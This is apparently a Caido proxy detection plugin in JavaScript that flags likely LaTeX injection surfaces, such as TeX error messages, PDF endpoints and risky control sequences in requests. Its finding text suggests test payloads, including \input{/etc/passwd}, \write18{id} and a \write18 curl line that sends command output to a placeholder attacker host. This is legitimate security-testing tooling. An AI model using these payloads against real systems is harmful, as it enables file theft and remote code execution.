/**
 * OpenHunt Detection: LaTeX Injection Surface
 * ID: hunt-latex-injection-surface
 * Category: Injection (Derived)
 * Colour: #f59e0b
 * Dedup: per-host-path
 * Skill refs: ~/.claude/skills/latex-injection/
 * Community overlap: none
 */
/**
 * Case-insensitive header lookup helper.
 * Caido SDK getHeaders() returns original-case keys (e.g. Content-Type, X-Powered-By).
 * This helper normalises them to lowercase for consistent access.
 */
function lowerHeaders(hdrs) {
  const out = {};
  const keys = Object.keys(hdrs);
  for (let i = 0; i < keys.length; i++) {
    out[keys[i].toLowerCase()] = hdrs[keys[i]];
  }
  return out;
}

export async function run({ request, response }, sdk) {
  if (!response) return;

  const host = request.getHost();
  const path = request.getPath();
  const method = request.getMethod();
  const query = request.getQuery() ?? '';
  const reqBody = request.getBody()?.toText() ?? '';
  const reqHeaders = lowerHeaders(request.getHeaders());
  const reqContentType = (reqHeaders['content-type']?.[0] ?? '').toLowerCase();
  const respHeaders = lowerHeaders(response.getHeaders());
  const respContentType = (respHeaders['content-type']?.[0] ?? '').toLowerCase();
  const xGenerator = (respHeaders['x-generator']?.[0] ?? '').toLowerCase();
  const respBody = response.getBody()?.toText() ?? '';

  if ((response.getBody()?.length ?? 0) > 500000) return;

  const findings = [];
  const fullInput = query + ' ' + reqBody;

  // =========================================================================
  // PRONG A: Response-side — TeX error indicators in response body
  // =========================================================================

  // --- Detection A1: TeX compiler name leak ---
  const compilerPatterns = [
    { re: /\bpdflatex\b/i, name: 'pdflatex compiler name' },
    { re: /\bxelatex\b/i, name: 'xelatex compiler name' },
    { re: /\blualatex\b/i, name: 'lualatex compiler name' },
    { re: /\bkpathsea\b/i, name: 'kpathsea (TeX path search library)' },
  ];

  for (const { re, name } of compilerPatterns) {
    if (re.test(respBody)) {
      findings.push({
        title: 'DETECT: LaTeX Compiler Name in Response',
        detail: 'Response body contains a TeX compiler name: ' + name + '\n'
          + 'This indicates the application uses a LaTeX backend for PDF/document generation.\n'
          + 'If user input reaches the LaTeX compiler, injection may achieve LFI or RCE.\n'
          + 'Test: inject \\input{/etc/passwd} or \\write18{id} into any text/formula input field.',
        confidence: 'High',
        slug: 'texcompiler',
      });
      break;
    }
  }

  // --- Detection A2: LaTeX compilation error messages ---
  const texErrorPatterns = [
    { re: /!\s*Undefined control sequence/i, name: '! Undefined control sequence' },
    { re: /!\s*Emergency stop/i, name: '! Emergency stop' },
    { re: /LaTeX Error:/i, name: 'LaTeX Error: prefix' },
    { re: /Runaway argument/i, name: 'Runaway argument (LaTeX parsing error)' },
    { re: /\.tex:\d+:/i, name: '.tex:<line>: file:line error reference' },
  ];

  for (const { re, name } of texErrorPatterns) {
    if (re.test(respBody)) {
      findings.push({
        title: 'DETECT: LaTeX Compilation Error in Response',
        detail: 'Response body contains a LaTeX compilation error message: ' + name + '\n'
          + 'This confirms user input is being processed by a LaTeX compiler.\n'
          + 'LaTeX injection can lead to: LFI via \\input{}, SSRF via \\write18{curl ...}, RCE via \\write18{} (shell-escape enabled).\n'
          + 'Test payloads: \\input{/etc/passwd}, \\lstinputlisting{/etc/passwd}, $\\{\\hbox{\\tt \\string\\input\\{/etc/passwd\\}}\\}$',
        confidence: 'High',
        slug: 'texerror',
      });
      break;
    }
  }

  // =========================================================================
  // PRONG B: Response-side — PDF generation endpoint detection
  // =========================================================================

  // --- Detection B1: PDF response to a POST with text input ---
  if (respContentType.includes('application/pdf') && method === 'POST') {
    findings.push({
      title: 'DETECT: PDF Generation Surface (POST Request)',
      detail: 'A POST request returned a PDF response (application/pdf).\n'
        + 'Server-side PDF generation endpoints are potential injection surfaces.\n'
        + 'If the PDF is rendered via LaTeX, pdflatex/xelatex may be processing user input.\n'
        + 'Test: inject \\input{/etc/passwd} or LaTeX control sequences into form fields and trigger the PDF endpoint.',
      confidence: 'Medium',
      slug: 'pdfpost',
    });
  }

  // --- Detection B2: PDF generator identified via X-Generator header ---
  const pdfGenerators = [
    { re: /wkhtmltopdf/i, name: 'wkhtmltopdf' },
    { re: /weasyprint/i, name: 'WeasyPrint' },
    { re: /prince/i, name: 'Prince' },
  ];

  for (const { re, name } of pdfGenerators) {
    if (re.test(xGenerator)) {
      findings.push({
        title: 'DETECT: PDF Generation Surface (X-Generator: ' + name + ')',
        detail: 'Response X-Generator header identifies a server-side PDF rendering engine: ' + name + '\n'
          + 'While ' + name + ' is not LaTeX-based, it accepts HTML/CSS as input.\n'
          + 'Test for HTML injection in PDF rendering: <script>, CSS @import, SSRF via external resources.\n'
          + 'If any backend pre-processes input through LaTeX, also test \\write18{} payloads.',
        confidence: 'Medium',
        slug: 'pdfgen-' + name.toLowerCase().replace(/[^a-z0-9]/g, ''),
      });
      break;
    }
  }

  // =========================================================================
  // PRONG C: Request-side — LaTeX control sequences in input
  // =========================================================================

  // --- Detection C1: High-risk LaTeX file/command injection sequences ---
  const latexHighRiskPatterns = [
    { re: /\\input\{/i, name: '\\input{} — file inclusion' },
    { re: /\\include\{/i, name: '\\include{} — file inclusion' },
    { re: /\\write18\{/i, name: '\\write18{} — shell escape (RCE)' },
    { re: /\\lstinputlisting\{/i, name: '\\lstinputlisting{} — file read via listings package' },
    { re: /\\verbatiminput\{/i, name: '\\verbatiminput{} — verbatim file read' },
  ];

  for (const { re, name } of latexHighRiskPatterns) {
    if (re.test(fullInput)) {
      findings.push({
        title: 'DETECT: LaTeX File/Command Injection Sequence in Request',
        detail: 'Request contains a high-risk LaTeX control sequence: ' + name + '\n'
          + 'If this input reaches a LaTeX compiler, it may read arbitrary files or execute commands.\n'
          + 'Impact: LFI via \\input{/etc/passwd}, RCE via \\write18{id} (requires shell-escape enabled).',
        confidence: 'High',
        slug: 'latexhigh',
      });
      break;
    }
  }

  // --- Detection C2: LaTeX-named parameter or Content-Type: application/x-latex ---
  if (reqContentType.includes('application/x-latex')) {
    findings.push({
      title: 'DETECT: LaTeX Content-Type in Request (application/x-latex)',
      detail: 'Request uses Content-Type: application/x-latex.\n'
        + 'This indicates a dedicated LaTeX input endpoint.\n'
        + 'Test: \\write18{id}, \\input{/etc/passwd}, \\immediate\\write18{curl attacker.com/$(id)}',
      confidence: 'High',
      slug: 'latexct',
    });
  } else {
    // Check for LaTeX-named parameters with backslash commands
    const latexParamPatterns = [
      { re: /(?:^|[?&])(?:latex|tex|formula|math|source|template)=[^&]*\\[a-z]/i, name: 'LaTeX-named parameter with backslash commands (query string)' },
    ];

    for (const { re, name } of latexParamPatterns) {
      if (re.test(query)) {
        findings.push({
          title: 'DETECT: LaTeX-Named Parameter with Control Sequence in Request',
          detail: 'Request contains a parameter named latex/tex/formula/math/source/template with a backslash command value.\n'
            + 'Pattern matched: ' + name + '\n'
            + 'If the parameter value is passed to a LaTeX compiler, injection is likely.\n'
            + 'Test: \\input{/etc/passwd}, \\write18{id}',
          confidence: 'Medium',
          slug: 'latexparam',
        });
        break;
      }
    }

    // Also check request body for latex-named params with backslash commands
    if (!findings.some(f => f.slug === 'latexparam')) {
      if (/(?:^|[&\n])(?:latex|tex|formula|math|source|template)=[^&\n]*\\[a-z]/i.test(reqBody)) {
        findings.push({
          title: 'DETECT: LaTeX-Named Parameter with Control Sequence in Request Body',
          detail: 'Request body contains a parameter named latex/tex/formula/math/source/template with a backslash command value.\n'
            + 'If the parameter value is passed to a LaTeX compiler, injection is likely.\n'
            + 'Test: \\input{/etc/passwd}, \\write18{id}',
          confidence: 'Medium',
          slug: 'latexparam',
        });
      }
    }
  }

  // =========================================================================
  // PRONG D: Request-side — PDF/rendering endpoint path and math parameter patterns
  // =========================================================================

  const renderPathPatterns = [
    { re: /\/render\b/i, name: '/render path segment' },
    { re: /\/compile\b/i, name: '/compile path segment' },
    { re: /\/pdf\b/i, name: '/pdf path segment' },
    { re: /\/generate\b/i, name: '/generate path segment' },
    { re: /\/preview\b/i, name: '/preview path segment' },
    { re: /\/latex\b/i, name: '/latex path segment' },
    { re: /\/typeset\b/i, name: '/typeset path segment' },
  ];

  const mathParamPatterns = [
    { re: /(?:^|[?&])math=/i, name: 'math= query parameter' },
    { re: /(?:^|[?&])equation=/i, name: 'equation= query parameter' },
    { re: /(?:^|[?&])formula=/i, name: 'formula= query parameter' },
  ];

  let renderPathMatch = null;
  for (const { re, name } of renderPathPatterns) {
    if (re.test(path)) {
      renderPathMatch = name;
      break;
    }
  }

  let mathParamMatch = null;
  for (const { re, name } of mathParamPatterns) {
    if (re.test(query) || re.test(reqBody)) {
      mathParamMatch = name;
      break;
    }
  }

  if (renderPathMatch || mathParamMatch) {
    const matchDesc = renderPathMatch
      ? renderPathMatch
      : (mathParamMatch || 'rendering parameter');
    findings.push({
      title: 'DETECT: LaTeX/PDF Rendering Endpoint Pattern',
      detail: 'Request matches a PDF/LaTeX rendering endpoint pattern: ' + matchDesc + '\n'
        + 'Path: ' + path + '\n'
        + 'Rendering endpoints accepting user-controlled math or text may use LaTeX as a backend.\n'
        + 'Test: inject \\input{/etc/passwd} into the rendering parameter and observe the generated output.',
      confidence: 'Low',
      slug: 'renderpath',
    });
  }

  // =========================================================================
  // Create findings
  // =========================================================================

  for (const f of findings) {
    const dedupeKey = 'detect:hunt-latex-injection-surface:' + host + ':' + path + ':' + f.slug;

    await sdk.findings.create({
      title: f.title,
      description: 'Host: ' + host + '\nPath: ' + path + '\nMethod: ' + method + '\nConfidence: ' + f.confidence + '\n' + f.detail + '\nSkill: ~/.claude/skills/latex-injection/',
      reporter: 'openhunt-detect',
      request,
      dedupeKey: dedupeKey,
    });
  }
}
